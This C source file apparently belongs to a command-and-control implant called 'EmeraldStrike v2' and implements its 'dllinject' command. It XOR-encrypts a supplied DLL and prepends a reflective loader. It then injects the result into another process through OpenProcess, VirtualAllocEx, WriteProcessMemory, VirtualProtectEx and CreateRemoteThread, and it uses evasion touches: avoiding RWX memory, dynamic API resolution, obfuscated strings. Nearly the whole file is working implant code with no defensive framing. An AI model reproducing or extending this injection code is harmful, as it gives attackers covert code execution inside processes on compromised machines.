// EmeraldStrike v2 — dllinject command (src/commands/cmd_dllinject.cc, P3 W-D3)
//
// CS semantics (user guide, Native/dllinject): "Opens the process and
// injects a Reflective DLL." Wire (frozen in W-D spec):
//   pid:int32 -> dll_data:b64 (raw .dll file bytes, FILE layout)
//
// Implementation: a migrate-blob generalization. The proven G5 RDI
// bootstrap (include/es_bootstrap.h) is the reflective loader:
//   [ES_BOOTSTRAP_BYTES][16-byte descriptor LE][XOR-encrypted dll]
// with dll_size = the raw file length (bytes arrive in file layout —
// no section reconstruction, unlike migrate which rebuilds its own
// mapped image). Delivery is the same zero-RWX chain:
//   OpenProcess -> VirtualAllocEx(PAGE_READWRITE) -> WriteProcessMemory
//   -> VirtualProtectEx(PAGE_EXECUTE_READ) -> CreateRemoteThread(blob_base)
//
// In the target: the bootstrap maps the DLL per-section, resolves its
// imports/relocs, registers its unwind tables and calls DllMain
// (DLL_PROCESS_ATTACH). The beacon keeps running (no Running=FALSE —
// that is migrate's semantic, not inject's).
//
// CFG caveat (frozen decision, mirrors migrate): CreateRemoteThread
// enters at the blob base; on a CFG-enabled target the thread may
// fail-fast 0xC0000409. The operator picks a non-CFG sacrificial
// process — same documented-plain primitive class as migrate/CRT.

#include "config.h"
#ifdef INCLUDE_CMD_DLLINJECT

#include "commands.h"
#include "common.h"
#include "es_bootstrap.h"

#define ES_INJ_MAGIC     0x53524449u  // "IDRS" LE (frozen descriptor contract)
#define ES_INJ_VERSION   1
#define ES_INJ_DESC_LEN  16

static char* _append_u32(char* p, DWORD v) {
    char tmp[16];
    int ti = 0;
    if (v == 0) { *p++ = '0'; return p; }
    while (v > 0) { tmp[ti++] = (char)('0' + (v % 10)); v /= 10; }
    for (int j = ti - 1; j >= 0; j--) *p++ = tmp[j];
    return p;
}

static VOID _append_str(char** p, const char* s) {
    while (*s) *(*p)++ = *s++;
}

// Per-call random XOR key 1..255 (migrate pattern: GetTickCount xor PID,
// dynamically resolved; forced nonzero).
static DWORD _inj_xor_key(PINSTANCE inst) {
    typedef DWORD (WINAPI *fnESGetTickCount)(VOID);
    fnESGetTickCount pGetTickCount = NULL;
    HMODULE hK32 = inst->Win32.LoadLibraryA(XSTR("kernel32.dll"));
    if (hK32) {
        pGetTickCount = (fnESGetTickCount)inst->Win32.GetProcAddress(
            hK32, XSTR("GetTickCount"));
    }
    DWORD key = 0;
    if (pGetTickCount) key = pGetTickCount();
    key ^= inst->Win32.GetCurrentProcessId();
    key &= 0xFF;
    if (key == 0) key = 1;
    return key;
}

static const char* _inj_step_name(DWORD step) {
    switch (step) {
        case 1: return XSTR("OpenProcess");
        case 2: return XSTR("VirtualAllocEx");
        case 3: return XSTR("WriteProcessMemory");
        case 4: return XSTR("VirtualProtectEx");
        case 5: return XSTR("CreateRemoteThread");
        default: return XSTR("unknown");
    }
}

static VOID _inj_fail(PINSTANCE inst, PPACKAGE response, DWORD step) {
    DWORD gle = inst->Win32.GetLastError ? inst->Win32.GetLastError() : 0;
    char errbuf[160] = {0};
    char* p = errbuf;
    _append_str(&p, "dllinject failed at step ");
    p = _append_u32(p, step);
    _append_str(&p, " (");
    _append_str(&p, _inj_step_name(step));
    _append_str(&p, "), GLE=");
    p = _append_u32(p, gle);
    package_add_string(inst, response, errbuf);
    response->is_error = TRUE;
}

VOID cmd_dllinject(PINSTANCE inst, PPARSER args, PPACKAGE response) {
    // Wire order is the contract: pid then dll bytes.
    DWORD pid = parser_int32(args);
    DWORD dll_len = 0;
    BYTE* dll = parser_bytes(args, &dll_len);

    if (pid == 0 || !dll || dll_len < 0x40 || dll[0] != 'M' || dll[1] != 'Z') {
        package_add_string(inst, response,
            XSTR("Usage: dllinject <pid> <dll bytes> (valid PE required)"));
        response->is_error = TRUE;
        return;
    }

    DWORD key = _inj_xor_key(inst);

    SIZE_T total = (SIZE_T)ES_BOOTSTRAP_SIZE + ES_INJ_DESC_LEN + dll_len;
    BYTE* blob = (BYTE*)es_malloc(inst, total);
    if (!blob) {
        package_add_string(inst, response, XSTR("dllinject: blob allocation failed"));
        response->is_error = TRUE;
        return;
    }

    // [bootstrap][descriptor][XOR dll] — the dll arrives in FILE layout,
    // exactly what the bootstrap's section copier reads.
    es_memcpy(blob, (PVOID)ES_BOOTSTRAP_BYTES, ES_BOOTSTRAP_SIZE);
    BYTE* desc = blob + ES_BOOTSTRAP_SIZE;
    BYTE* payload = desc + ES_INJ_DESC_LEN;

    desc[0] = (BYTE)(ES_INJ_MAGIC & 0xFF);
    desc[1] = (BYTE)((ES_INJ_MAGIC >> 8) & 0xFF);
    desc[2] = (BYTE)((ES_INJ_MAGIC >> 16) & 0xFF);
    desc[3] = (BYTE)((ES_INJ_MAGIC >> 24) & 0xFF);
    desc[4] = (BYTE)(dll_len & 0xFF);
    desc[5] = (BYTE)((dll_len >> 8) & 0xFF);
    desc[6] = (BYTE)((dll_len >> 16) & 0xFF);
    desc[7] = (BYTE)((dll_len >> 24) & 0xFF);
    desc[8]  = (BYTE)key;
    desc[9]  = ES_INJ_VERSION;
    desc[10] = 0; desc[11] = 0;
    desc[12] = 0; desc[13] = 0; desc[14] = 0; desc[15] = 0;

    es_memcpy(payload, dll, dll_len);
    for (DWORD i = 0; i < dll_len; i++) payload[i] ^= (BYTE)key;

    // ── Remote delivery (zero RWX: RW write, RX execute) ──
    DWORD step = 1;
    HANDLE hProcess = NULL;
    HANDLE hThread = NULL;
    LPVOID remote = NULL;
    SIZE_T written = 0;
    DWORD old_protect = 0;

    hProcess = inst->Win32.OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
    if (!hProcess) goto fail;

    step = 2;
    remote = inst->Win32.VirtualAllocEx(
        hProcess, NULL, total, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!remote) goto fail;

    step = 3;
    if (!inst->Win32.WriteProcessMemory(hProcess, remote, blob,
                                        (SIZE_T)total, &written)) {
        goto fail;
    }

    step = 4;
    if (!inst->Win32.VirtualProtectEx(hProcess, remote, total,
                                       PAGE_EXECUTE_READ, &old_protect)) {
        goto fail;
    }

    step = 5;
    hThread = inst->Win32.CreateRemoteThread(
        hProcess, NULL, 0, (LPTHREAD_START_ROUTINE)remote, NULL, 0, NULL);
    if (!hThread) goto fail;

    inst->Win32.CloseHandle(hThread);
    inst->Win32.CloseHandle(hProcess);
    es_free(inst, blob);

    {
        char okbuf[128] = {0};
        char* p = okbuf;
        _append_str(&p, "injected ");
        p = _append_u32(p, dll_len);
        _append_str(&p, " byte DLL into pid ");
        p = _append_u32(p, pid);
        package_add_string(inst, response, okbuf);
    }
    return;

fail:
    _inj_fail(inst, response, step);
    if (remote && hProcess) {
        // free attempt: back to RW is unnecessary; VirtualFreeEx handles RX
        typedef BOOL (WINAPI *fnVFE)(HANDLE, LPVOID, SIZE_T, DWORD);
        fnVFE pVFE = (fnVFE)inst->Win32.GetProcAddress(
            (HMODULE)inst->Modules.Kernel32, XSTR("VirtualFreeEx"));
        if (pVFE) pVFE(hProcess, remote, 0, MEM_RELEASE);
    }
    if (hThread) inst->Win32.CloseHandle(hThread);
    if (hProcess) inst->Win32.CloseHandle(hProcess);
    es_free(inst, blob);
}

#endif // INCLUDE_CMD_DLLINJECT
